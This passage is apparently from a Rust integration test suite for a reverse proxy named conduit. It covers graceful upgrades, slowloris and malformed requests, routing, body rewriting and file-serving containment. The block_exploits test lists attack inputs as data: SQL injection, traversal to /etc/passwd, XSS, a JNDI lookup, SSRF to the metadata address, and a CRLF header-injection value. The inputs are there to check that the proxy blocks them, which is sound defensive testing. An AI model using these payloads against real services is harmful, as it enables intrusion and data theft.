    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let mut old = Proxy {
        child: spawn(&cfg_path, &[], "old.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let open = || {
        let (mut s, head) = open_upgrade(http_port, &websocket_request("ws.test"));
        assert!(head.starts_with("HTTP/1.1 101"), "{head}");
        echo(&mut s, b"hello");
        s
    };
    let mut before: Vec<TcpStream> = (0..5).map(|_| open()).collect();

    let new = Proxy {
        child: spawn(&cfg_path, &["--upgrade"], "new.log"),
        dir: dir.clone(),
    };
    let sock = dir.join("upgrade.sock");
    wait_until("the upgrade socket", Duration::from_secs(4), || {
        sock.exists()
    });
    signal(old.child.id(), "-QUIT");
    let quit = Instant::now();

    // Both processes accept for a while; old connections keep flowing.
    thread::sleep(Duration::from_millis(500));
    for s in &mut before {
        echo(s, b"right after SIGQUIT");
    }
    let _early = open();

    // Once the old process stops accepting, everything new reaches the new one, while the
    // old WebSockets still flow during its grace period.
    thread::sleep(Duration::from_millis(5_500).saturating_sub(quit.elapsed()));
    assert_eq!(
        status_json(admin)["pid"],
        serde_json::json!(new.child.id()),
        "the old process still accepts"
    );
    let mut after = open();
    for s in &mut before {
        echo(s, b"during the grace period");
    }

    // The old process ends after 5 s + shutdown_grace + shutdown_timeout and closes what
    // it still holds.
    let status = wait_exit(&mut old.child, Duration::from_secs(20));
    let exited = quit.elapsed();
    assert!(status.success(), "old process exited with {status}");
    assert!(
        exited >= Duration::from_secs(7) && exited < Duration::from_secs(12),
        "old process exited {exited:?} after SIGQUIT"
    );
    for s in &mut before {
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        let mut b = [0u8; 16];
        let gone = match s.write_all(b"still there?") {
            Err(_) => true,
            Ok(()) => !matches!(s.read(&mut b), Ok(n) if n > 0),
        };
        assert!(gone, "an old WebSocket outlived the old process");
    }
    // Each WebSocket the old process closed still gets its access log line.
    let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
    let upgrades: Vec<&str> = log
        .lines()
        .filter(|l| l.contains("\"status\":101"))
        .collect();
    let logged = upgrades
        .iter()
        .filter(|l| l.contains("\"error\":\"Cancelled\""))
        .count();
    assert!(
        logged >= before.len(),
        "{logged} WebSocket lines logged, want at least {}; every 101 line:\n{}",
        before.len(),
        upgrades.join("\n")
    );
    echo(&mut after, b"after the old process exited");
    let mut fresh = open();
    echo(&mut fresh, b"new connection");
    eprintln!("upgrade with WebSockets: old process exited {exited:?} after SIGQUIT");
    drop(new);
    std::mem::forget(old);
}

/// Idle and slow clients cannot hold connections: an idle keep-alive connection closes after
/// `keepalive_timeout` whatever the client's `Keep-Alive` header asks, and oversized or
/// malformed request heads get an error instead of a hang.
#[test]
fn idle_and_malformed_clients() {
    let dir = test_dir("clients");
    let (up, _) = echo_upstream();
    let http_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
defaults:
  keepalive_timeout: 1s
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);

    for keep_alive in ["", "Keep-Alive: timeout=600\r\n"] {
        let mut s = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        write!(s, "GET / HTTP/1.1\r\nHost: a.test\r\n{keep_alive}\r\n").unwrap();
        let mut conn = BufReader::new(s);
        let a = keepalive_exchange(&mut conn, b"").unwrap();
        assert_eq!(a.status, 200);
        let idle = idle_close(conn.get_mut());
        assert!(
            idle >= Duration::from_millis(800) && idle < Duration::from_secs(3),
            "idle keep-alive connection ({keep_alive:?}) closed after {idle:?}"
        );
    }

    let head_status = |head: Vec<u8>| {
        let mut s = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        let _ = s.write_all(&head);
        let mut b = [0u8; 64];
        let n = s.read(&mut b).unwrap_or(0);
        String::from_utf8_lossy(&b[..n])
            .split("\r\n")
            .next()
            .unwrap_or("")
            .to_string()
    };
    let big = |n| {
        let mut h = b"GET / HTTP/1.1\r\nHost: a.test\r\nX-Big: ".to_vec();
        h.extend(std::iter::repeat_n(b'a', n));
        h.extend_from_slice(b"\r\n\r\n");
        h
    };
    let many: String = (0..300).map(|i| format!("X-{i}: v\r\n")).collect();
    // Pingora takes request heads up to 1 MiB.
    assert_eq!(
        head_status(big(64 << 10)),
        "HTTP/1.1 200 OK",
        "64 KiB header"
    );
    for (what, head) in [
        ("2 MiB header", big(2 << 20)),
        (
            "300 headers",
            format!("GET / HTTP/1.1\r\nHost: a.test\r\n{many}\r\n").into_bytes(),
        ),
        ("not HTTP", b"\x16\x03\x01\x00\xff garbage\r\n\r\n".to_vec()),
    ] {
        let status = head_status(head);
        assert!(
            status.starts_with("HTTP/1.1 4"),
            "{what}: answered {status:?}"
        );
    }
    // Still serving.
    assert_eq!(http(http_port, "a.test", "/", &[]).status, 200);
}

/// A client sending its request head a little at a time (slowloris) is cut off once the head
/// has taken longer than the read timeout (60 s, Pingora's), not kept forever. Slow, so
/// `--ignored`.
#[test]
#[ignore]
fn slow_request_head_is_cut_off() {
    let dir = test_dir("slowloris");
    let (up, _) = echo_upstream();
    let http_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let mut s = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
    let start = Instant::now();
    s.write_all(b"GET / HTTP/1.1\r\nHost: a.test\r\n").unwrap();
    let cut = loop {
        thread::sleep(Duration::from_secs(2));
        if s.write_all(b"X-Slow: 1\r\n").is_err() || start.elapsed() > Duration::from_secs(90) {
            break start.elapsed();
        }
    };
    assert!(
        cut > Duration::from_secs(55) && cut < Duration::from_secs(70),
        "cut off after {cut:?}"
    );
}

/// CPU time (user + system) of a process, from /proc.
fn cpu_time(pid: u32) -> Duration {
    let stat = std::fs::read_to_string(format!("/proc/{pid}/stat")).unwrap();
    // Fields after the command name, which is in parentheses and may contain spaces.
    let rest = &stat[stat.rfind(')').unwrap() + 2..];
    let f: Vec<u64> = rest
        .split(' ')
        .skip(11)
        .take(2)
        .map(|v| v.parse().unwrap())
        .collect();
    Duration::from_millis((f[0] + f[1]) * 10)
}

/// Out of file descriptors (more idle clients than `ulimit -n` allows): conduit keeps running
/// without spinning on failed accepts, and serves again once clients leave.
#[test]
fn file_descriptors_run_out() {
    let dir = test_dir("nofile");
    let (up, _) = echo_upstream();
    let http_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{up}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let stderr = std::fs::File::create(dir.join("conduit.log")).unwrap();
    // The limit is set by a shell that then becomes conduit (exec keeps the death signal).
    let child = Command::new("sh")
        .die_with_tests()
        .arg("-c")
        .arg(format!(
            "ulimit -n 128 && exec '{}' run -c '{}'",
            env!("CARGO_BIN_EXE_conduit"),
            cfg_path.display()
        ))
        .stdout(Stdio::null())
        .stderr(stderr)
        .spawn()
        .unwrap();
    let pid = child.id();
    let mut proxy = Proxy {
        child,
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    assert_eq!(http(http_port, "a.test", "/", &[]).status, 200);

    // Far more connections than descriptors: those past the limit wait in the backlog.
    let idle: Vec<TcpStream> = (0..250)
        .filter_map(|_| TcpStream::connect(("127.0.0.1", http_port)).ok())
        .collect();
    wait_until("descriptors used up", Duration::from_secs(5), || {
        open_fds(pid) >= 120
    });
    let cpu = cpu_time(pid);
    thread::sleep(Duration::from_secs(3));
    let spent = cpu_time(pid) - cpu;
    assert!(
        spent < Duration::from_millis(500),
        "{spent:?} of CPU in 3 s while out of descriptors"
    );
    assert!(proxy.child.try_wait().unwrap().is_none(), "conduit exited");

    drop(idle);
    wait_until("serving again", Duration::from_secs(10), || {
        let mut s = match TcpStream::connect(("127.0.0.1", http_port)) {
            Ok(s) => s,
            Err(_) => return false,
        };
        s.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
        s.write_all(request("/", "a.test", &[]).as_bytes()).is_ok()
            && read_all(&mut s).starts_with(b"HTTP/1.1 200")
    });
    let log = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!log.contains("panicked"), "{log}");
}

/// The body of a chunked HTTP/1.1 response.
fn dechunk(body: &str) -> String {
    let mut out = String::new();
    let mut rest = body;
    while let Some((size, after)) = rest.split_once("\r\n") {
        let n = usize::from_str_radix(size.trim(), 16).unwrap_or(0);
        if n == 0 {
            break;
        }
        out.push_str(&after[..n]);
        rest = &after[n + 2..];
    }
    out
}

/// An upstream for `body_replace`: HTML sent in small pieces (chunked, or with a length on
/// `/len`), JSON on `/json`, and a body marked gzip on `/gz`. Each answer says which
/// Accept-Encoding and Range it received.
fn html_upstream() -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            thread::spawn(move || {
                let mut stream = stream;
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut head = String::new();
                loop {
                    let mut line = String::new();
                    if reader.read_line(&mut line).unwrap_or(0) == 0 {
                        return;
                    }
                    if line == "\r\n" {
                        break;
                    }
                    head.push_str(&line);
                }
                let path = head.split_whitespace().nth(1).unwrap_or("/").to_string();
                let seen = |name: &str| head_value(&head, name).unwrap_or_else(|| "none".into());
                let common = format!(
                    "X-Seen-AE: {}\r\nX-Seen-Range: {}\r\nETag: \"v1\"\r\n\
                     Last-Modified: Mon, 02 Nov 2026 10:00:00 GMT\r\nConnection: close\r\n",
                    seen("accept-encoding"),
                    seen("range"),
                );
                let pieces = [
                    "<a href=\"http://inter",
                    "nal:8080/x\">http://internal:80",
                    "80</a> http://internal:8080",
                ];
                let whole: String = pieces.concat();
                let w = &mut stream;
                let _ = match path.as_str() {
                    "/len" => write!(
                        w,
                        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n{common}Content-Length: {}\r\n\r\n{whole}",
                        whole.len()
                    ),
                    "/json" | "/gz" => write!(
                        w,
                        "HTTP/1.1 200 OK\r\nContent-Type: {}\r\n{common}Content-Length: {}\r\n\r\n{whole}",
                        if path == "/json" {
                            "application/json"
                        } else {
                            "text/html\r\nContent-Encoding: gzip"
                        },
                        whole.len()
                    ),
                    _ => {
                        let _ = write!(
                            w,
                            "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n{common}Transfer-Encoding: chunked\r\n\r\n"
                        );
                        for p in pieces {
                            let _ = write!(w, "{:x}\r\n{p}\r\n", p.len());
                            let _ = w.flush();
                            thread::sleep(Duration::from_millis(30));
                        }
                        write!(w, "0\r\n\r\n")
                    }
                };
            });
        }
    });
    port
}

/// `proxy` rules (another upstream, a changed path) and `body_replace`, over the wire.
#[test]
fn routes_and_body_replace() {
    let dir = test_dir("routes");
    let (a, _) = echo_upstream();
    let (b, _) = echo_upstream();
    let html = html_upstream();
    let http_port = free_port();
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 1
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
upstreams:
  api: {{ backends: ["http://127.0.0.1:{b}"] }}
sites:
  - id: a
    hosts: [a.test]
    upstream: http://127.0.0.1:{a}
    plugins:
      - rules:
          - name: admin
            match: {{ path: {{ prefix: /admin }} }}
            action: {{ deny: 403 }}
          - name: api
            match: {{ path: {{ prefix: /api/ }} }}
            action: {{ proxy: {{ upstream: api, strip_prefix: /api }} }}
          - name: legacy
            match: {{ path: {{ regex: "^/old/" }} }}
            action: {{ proxy: {{ rewrite: {{ regex: "^/old/(.*)$", to: "/new/${{1}}" }} }} }}
          - name: canary
            match: {{ headers: {{ x-canary: {{ equals: "1" }} }} }}
            action: {{ proxy: {{ upstream: "http://127.0.0.1:{b}", add_prefix: /canary }} }}
      - rules:
          - match: {{ path: {{ exact: /api/blocked }} }}
            action: {{ deny: 451 }}
  - id: h
    hosts: [h.test]
    upstream: http://127.0.0.1:{html}
    plugins:
      - body_replace:
          replace:
            - {{ from: "http://internal:8080", to: "https://h.test" }}
  - id: hc
    hosts: [hc.test]
    upstream: http://127.0.0.1:{html}
    cache: {{ default_ttl: 1m }}
    plugins:
      - body_replace:
          replace:
            - {{ from: "http://internal:8080", to: "https://h.test" }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);

    // (path, extra headers) -> (backend, request line it received)
    type Case<'a> = (&'a str, &'a [(&'a str, &'a str)], u16, &'a str);
    let cases: [Case; 7] = [
        ("/api/users?x=1", &[], b, "get /users?x=1 http/1.1"),
        // The encoded form of /api/ is routed too; the path goes out normalized.
        ("/%61pi/./v1/../v2", &[], b, "get /v2 http/1.1"),
        ("/api/a%20b?q=%20", &[], b, "get /a%20b?q=%20 http/1.1"),
        ("/api/", &[], b, "get / http/1.1"),
        ("/old/x/y?z", &[], a, "get /new/x/y?z http/1.1"),
        (
            "/page",
            &[("X-Canary", "1")],
            b,
            "get /canary/page http/1.1",
        ),
        ("/plain%20x?y", &[], a, "get /plain%20x?y http/1.1"),
    ];
    for (path, extra, backend, line) in cases {
        let r = http(http_port, "a.test", path, extra);
        assert_eq!(r.status, 200, "{path}: {r:?}");
        assert_eq!(r.header("x-backend"), Some(&*backend.to_string()), "{path}");
        assert_eq!(r.body.lines().next(), Some(line), "{path}");
    }
    assert_eq!(http(http_port, "a.test", "/admin/x", &[]).status, 403);
    // A routed request still meets the plugins after the rule.
    assert_eq!(http(http_port, "a.test", "/api/blocked", &[]).status, 451);

    let want = "<a href=\"https://h.test/x\">https://h.test</a> https://h.test";
    // Chunked upstream, the string split across chunks.
    let r = http(http_port, "h.test", "/", &[("Range", "bytes=0-3")]);
    assert_eq!(r.status, 200, "{r:?}");
    assert_eq!(r.header("transfer-encoding"), Some("chunked"));
    assert_eq!(dechunk(&r.body), want);
    assert_eq!(r.header("x-seen-range"), Some("none"));
    assert_eq!(r.header("etag"), None);
    assert_eq!(r.header("last-modified"), None);
    let r = http(http_port, "h.test", "/", &[("Accept-Encoding", "gzip")]);
    assert_eq!(r.header("x-seen-ae"), Some("none"));
    // A length from the upstream no longer holds.
    let r = http(http_port, "h.test", "/len", &[]);
    assert_eq!(r.header("content-length"), None);
    assert_eq!(dechunk(&r.body), want);
    // HTTP/1.0: the body ends with the connection.
    let mut s = TcpStream::connect(("127.0.0.1", http_port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(b"GET /len HTTP/1.0\r\nHost: h.test\r\n\r\n")
        .unwrap();
    let r = parse(&read_all(&mut s));
    assert_eq!((r.status, r.header("transfer-encoding")), (200, None));
    assert_eq!(r.body, want);
    // From the cache too, and whole even when a range is asked for: the range would be cut
    // from the upstream's bytes.
    for (i, range) in ["", "bytes=0-3"].into_iter().enumerate() {
        let extra: &[(&str, &str)] = if range.is_empty() {
            &[]
        } else {
            &[("Range", range)]
        };
        let r = http(http_port, "hc.test", "/len", extra);
        assert_eq!(r.status, 200, "{r:?}");
        assert_eq!(dechunk(&r.body), want, "{r:?}");
        let cached = r.header("cache-status").is_some_and(|c| c.contains("hit"));
        assert_eq!(cached, i == 1, "{r:?}");
    }
    // Other types, and bodies still encoded, pass as they are.
    for path in ["/json", "/gz"] {
        let r = http(http_port, "h.test", path, &[]);
        assert!(r.body.contains("http://internal:8080"), "{path}: {r:?}");
        assert!(r.header("content-length").is_some(), "{path}");
        assert_eq!(r.header("etag"), Some("\"v1\""), "{path}");
    }

    let log = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!log.contains("panicked"), "{log}");
}

/// An upstream that answers 200 "ok" and records each request line and its headers.
fn recording_upstream() -> (u16, Arc<std::sync::Mutex<Vec<String>>>) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let log = seen.clone();
    thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let log = log.clone();
            thread::spawn(move || {
                let mut reader = BufReader::new(stream.try_clone().unwrap());
                let mut stream = stream;
                loop {
                    let mut head = String::new();
                    loop {
                        let mut line = String::new();
                        match reader.read_line(&mut line) {
                            Ok(0) | Err(_) => return,
                            Ok(_) if line == "\r\n" => break,
                            Ok(_) => head.push_str(&line),
                        }
                    }
                    log.lock().unwrap().push(head);
                    if stream
                        .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
                        .is_err()
                    {
                        return;
                    }
                }
            });
        }
    });
    (port, seen)
}

#[test]
fn block_exploits() {
    let dir = test_dir("exploits");
    let (upstream, seen) = recording_upstream();
    let (http_port, admin) = (free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
access_log:
  path: {d}/access.log
sites:
  - id: shield
    hosts: [shield.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - block_exploits:
          skip_params: [token]
          except: [{{ match: {{ path: {{ prefix: /search }} }}, categories: [xss] }}]
  - id: watch
    hosts: [watch.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - block_exploits: {{ mode: log }}
"#,
            d = dir.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let get = |host: &str, path: &str, extra: &[(&str, &str)]| http(http_port, host, path, extra);
    let reached = |path: &str| {
        seen.lock()
            .unwrap()
            .iter()
            .any(|h| h.starts_with(&format!("GET {path} HTTP/1.1")))
    };

    // Ordinary requests, some close to an attack, reach the upstream unchanged.
    for path in [
        "/login?redirect_uri=http://localhost:3000/cb&scope=openid+profile",
        "/search?q=%3Cscript%3E",
        "/x?token=%3Cscript%3Ealert(1)%3C/script%3E&page=2",
        "/owner/repo/src/branch/main/.env.example",
        "/.well-known/acme-challenge/abc",
        "/list?sort=created_at&order=desc",
    ] {
        let r = get("shield.test", path, &[("User-Agent", "Mozilla/5.0")]);
        assert_eq!((r.status, r.body.as_str()), (200, "ok"), "{path}");
        assert!(reached(path), "{path} did not reach the upstream");
    }

    // Attacks are refused and never reach it.
    type Attack<'a> = (&'a str, &'a [(&'a str, &'a str)], &'a str);
    let attacks: &[Attack] = &[
        ("/item?id=1+union+select+null,null--", &[], "sqli"),
        ("/item?id=1%27%20or%20%271%27=%271", &[], "sqli"),
        ("/.env", &[], "dotfiles"),
        ("/static/..;/manager/html", &[], "traversal"),
        ("/dl?f=..%2F..%2F..%2Fetc%2Fpasswd", &[], "traversal"),
        ("/x?q=%3Cimg%20src=x%20onerror=alert(1)%3E", &[], "xss"),
        ("/search?q=1+union+select+1,2", &[], "sqli"),
        (
            "/",
            &[("User-Agent", "sqlmap/1.8.2#stable (https://sqlmap.org)")],
            "scanners",
        ),
        (
            "/",
            &[("X-Api-Version", "${jndi:ldap://198.51.100.1/a}")],
            "rce",
        ),
        (
            "/admin",
            &[("X-Middleware-Subrequest", "middleware")],
            "rce",
        ),
        (
            "/index.php?page=php://filter/resource=index.php",
            &[],
            "php",
        ),
        (
            "/fetch?url=http://169.254.169.254/latest/meta-data/",
            &[],
            "ssrf",
        ),
    ];
    for (path, headers, _) in attacks {
        let r = get("shield.test", path, headers);
        assert_eq!(r.status, 403, "{path} {headers:?}: {r:?}");
        assert!(!reached(path), "{path} reached the upstream");
    }

    // In log mode they pass, and are counted.
    for (path, headers, _) in attacks {
        let r = get("watch.test", path, headers);
        assert_eq!(r.status, 200, "{path} {headers:?}");
    }

    let m = http(admin, "localhost", "/metrics", &[]).body;
    for (cat, n) in [
        ("sqli", 3.0),
        ("dotfiles", 1.0),
        ("traversal", 2.0),
        ("xss", 1.0),
        ("scanners", 1.0),
        ("rce", 2.0),
        ("php", 1.0),
        ("ssrf", 1.0),
    ] {
        let block = [
            "site=\"shield\"",
            &format!("category=\"{cat}\""),
            "action=\"block\"",
        ];
        assert_eq!(
            metric(&m, "conduit_block_exploits_total", &block),
            Some(n),
            "{cat}"
        );
        let log = [
            "site=\"watch\"",
            &format!("category=\"{cat}\""),
            "action=\"log\"",
        ];
        assert_eq!(
            metric(&m, "conduit_block_exploits_total", &log),
            Some(n),
            "{cat}"
        );
    }
    wait_until("the access log", Duration::from_secs(5), || {
        let log = std::fs::read_to_string(dir.join("access.log")).unwrap_or_default();
        log.contains("\"blocked_by\":\"block_exploits:sqli\"")
            && log.contains("\"blocked_by\":\"block_exploits:rce\"")
    });
    let log = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(
        log.contains(
            "block_exploits: blocked sqli (sqli-union) in query: site shield, client 127.0.0.1, \
             GET shield.test/item?id=1+union+select+null,null--"
        ) && log.contains("block_exploits: detected sqli (sqli-union) in query: site watch"),
        "{log}"
    );
}

/// What `raw`, sent as is, gets back.
fn raw_request(port: u16, raw: &str) -> Resp {
    let mut s = TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(raw.as_bytes()).unwrap();
    parse(&read_all(&mut s))
}

#[test]
fn server_header() {
    let dir = test_dir("server-header");
    let (upstream, _) = echo_upstream();
    let (http_port, admin, dead) = (free_port(), free_port(), free_port());
    let cfg_path = dir.join("conduit.yaml");
    let write = |defaults: &str| {
        std::fs::write(
            &cfg_path,
            format!(
                r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
admin:
  listen: "127.0.0.1:{admin}"
defaults: {{ {defaults} }}
sites:
  - id: app
    hosts: [app.test]
    upstream: http://127.0.0.1:{upstream}
  - id: quiet
    hosts: [quiet.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - headers: {{ response: {{ remove: [server] }} }}
  - id: denied
    hosts: [denied.test]
    upstream: http://127.0.0.1:{upstream}
    plugins:
      - ip_filter: {{ deny: [127.0.0.0/8] }}
  - id: down
    hosts: [down.test]
    upstream: http://127.0.0.1:{dead}
"#,
                d = dir.display()
            ),
        )
        .unwrap()
    };
    write("");
    let proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(http_port);
    let get = |host: &str| http(http_port, host, "/", &[]);
    let malformed = || {
        raw_request(
            http_port,
            "GET / HTTP/1.1\r\nHost: app.test\r\nnot a header\r\n\r\n",
        )
    };
    let connect = || {
        raw_request(
            http_port,
            "CONNECT example.com:443 HTTP/1.1\r\nHost: example.com:443\r\n\r\n",
        )
    };

    // On by default: every response says `conduit`, the upstream's own included, without a
    // version.
    let r = get("app.test");
    assert_eq!((r.status, r.header("server")), (200, Some("conduit")));
    assert!(r.body.starts_with("get / http/1.1"), "{r:?}");
    for (r, status) in [
        (get("unknown.test"), 404),
        (get("denied.test"), 403),
        (get("down.test"), 502),
        (malformed(), 400),
        (connect(), 405),
    ] {
        assert_eq!((r.status, r.header("server")), (status, Some("conduit")));
        assert_eq!(
            r.headers
                .iter()
                .filter(|(k, _)| k.eq_ignore_ascii_case("server"))
                .count(),
            1
        );
    }
    // A site can still drop it.
    let r = get("quiet.test");
    assert_eq!((r.status, r.header("server")), (200, None));

    // Off after a reload: conduit's responses carry none, not even Pingora's name, and the
    // upstream's passes through.
    write("server_header: off");
    signal(proxy.child.id(), "-HUP");
    wait_until("the reload", Duration::from_secs(10), || {
        get("app.test").header("server") == Some("echo-upstream")
    });
    for (r, status) in [
        (get("unknown.test"), 404),
        (get("denied.test"), 403),
        (get("down.test"), 502),
        (malformed(), 400),
        (connect(), 405),
    ] {
        assert_eq!((r.status, r.header("server")), (status, None), "{r:?}");
    }
    assert_eq!(status_json(admin)["config"]["last_reload"]["ok"], true);

    // A value that is not a plain header value is refused; the running one stays.
    write("server_header: \"conduit\\r\\nX-Evil: 1\"");
    signal(proxy.child.id(), "-HUP");
    wait_until(
        "the failed reload is reported",
        Duration::from_secs(10),
        || status_json(admin)["config"]["last_reload"]["ok"] == false,
    );
    let r = get("app.test");
    assert_eq!(r.header("server"), Some("echo-upstream"));
    assert!(r.header("x-evil").is_none());
}

/// Policy and disk lookup must interpret percent escapes exactly once.
#[test]
fn security_file_path_decoded_once() {
    let dir = test_dir("security-path");
    let root = dir.join("www");
    std::fs::create_dir_all(root.join("admin")).unwrap();
    std::fs::write(root.join("admin/secret.txt"), "protected-marker").unwrap();
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
sites:
  - id: files
    hosts: [files.test]
    files: {{ root: {root} }}
    plugins:
      - rules:
          - match: {{ path: {{ prefix: /admin }} }}
            action: {{ deny: 403 }}
"#,
            d = dir.display(),
            root = root.display()
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg, &[], "stderr"),
        dir: dir.clone(),
    };
    wait_for_port(port);
    for path in ["/admin/secret.txt", "/%61dmin/secret.txt"] {
        assert_eq!(http(port, "files.test", path, &[]).status, 403);
    }
    assert_eq!(
        http(port, "files.test", "/%2561dmin/secret.txt", &[]).status,
        404
    );
    // A literal percent in a legitimate file name must survive the composed candidate.
    std::fs::create_dir(root.join("%61dmin")).unwrap();
    std::fs::write(root.join("%61dmin/secret.txt"), "literal-percent-marker").unwrap();
    assert_eq!(
        http(port, "files.test", "/%2561dmin/secret.txt", &[]).body,
        "literal-percent-marker"
    );
    assert_eq!(
        http(port, "files.test", "/%252e%252e/admin/secret.txt", &[]).status,
        404
    );
}

/// Exercise the actual syscall fallback, including replacement races, over HTTP.
#[test]
fn security_file_fallback_containment() {
    use std::os::unix::{fs::symlink, process::CommandExt};
    let dir = test_dir("security-fallback");
    let root = dir.join("www");
    let outside = dir.join("private");
    std::fs::create_dir_all(root.join("browse")).unwrap();
    std::fs::create_dir(&outside).unwrap();
    std::fs::write(outside.join("OUTSIDE-MARKER"), "OUTSIDE-MARKER").unwrap();
    std::fs::write(root.join("browse/allowed"), "inside").unwrap();
    std::fs::write(root.join("entry"), "inside").unwrap();
    symlink(outside.join("OUTSIDE-MARKER"), root.join("escape")).unwrap();
    symlink(&outside, root.join("escape-dir")).unwrap();
    let port = free_port();
    let cfg = dir.join("conduit.yaml");
    std::fs::write(
        &cfg,
        format!(
            r#"
server: {{ pid_file: {d}/pid, upgrade_sock: {d}/sock, shutdown_grace: 0s }}
listen: {{ http: ["127.0.0.1:{port}"] }}
sites:
  - id: files
    hosts: [files.test]
    files: {{ root: {root}, browse: true, index: [] }}
"#,
            d = dir.display(),
            root = root.display()
        ),
    )
    .unwrap();
    let mut command = Command::new(env!("CARGO_BIN_EXE_conduit"));
    command
        .die_with_tests()
        .args(["run", "-c"])
        .arg(&cfg)
        .stderr(std::fs::File::create(dir.join("stderr")).unwrap());
    // SAFETY: the child callback only uses stack data and async-signal-safe syscalls.
    unsafe {
        command.pre_exec(|| {
            let filter = [
                libc::sock_filter {
                    code: (libc::BPF_LD | libc::BPF_W | libc::BPF_ABS) as u16,
                    jt: 0,
                    jf: 0,
                    k: 0,
                },
                libc::sock_filter {
                    code: (libc::BPF_JMP | libc::BPF_JEQ | libc::BPF_K) as u16,
                    jt: 0,
                    jf: 1,
                    k: libc::SYS_openat2 as u32,
                },
                libc::sock_filter {
                    code: (libc::BPF_RET | libc::BPF_K) as u16,
                    jt: 0,
                    jf: 0,
                    k: libc::SECCOMP_RET_ERRNO | libc::ENOSYS as u32,
                },
                libc::sock_filter {
                    code: (libc::BPF_RET | libc::BPF_K) as u16,
                    jt: 0,
                    jf: 0,
                    k: libc::SECCOMP_RET_ALLOW,
                },
            ];
            let program = libc::sock_fprog {
                len: filter.len() as u16,
                filter: filter.as_ptr() as *mut _,
            };
            if libc::prctl(libc::PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0
                || libc::prctl(libc::PR_SET_SECCOMP, libc::SECCOMP_MODE_FILTER, &program) != 0
            {
                return Err(std::io::Error::last_os_error());
            }
            Ok(())
        });
    }
    let _proxy = Proxy {
        child: command.spawn().unwrap(),
        dir: dir.clone(),
    };
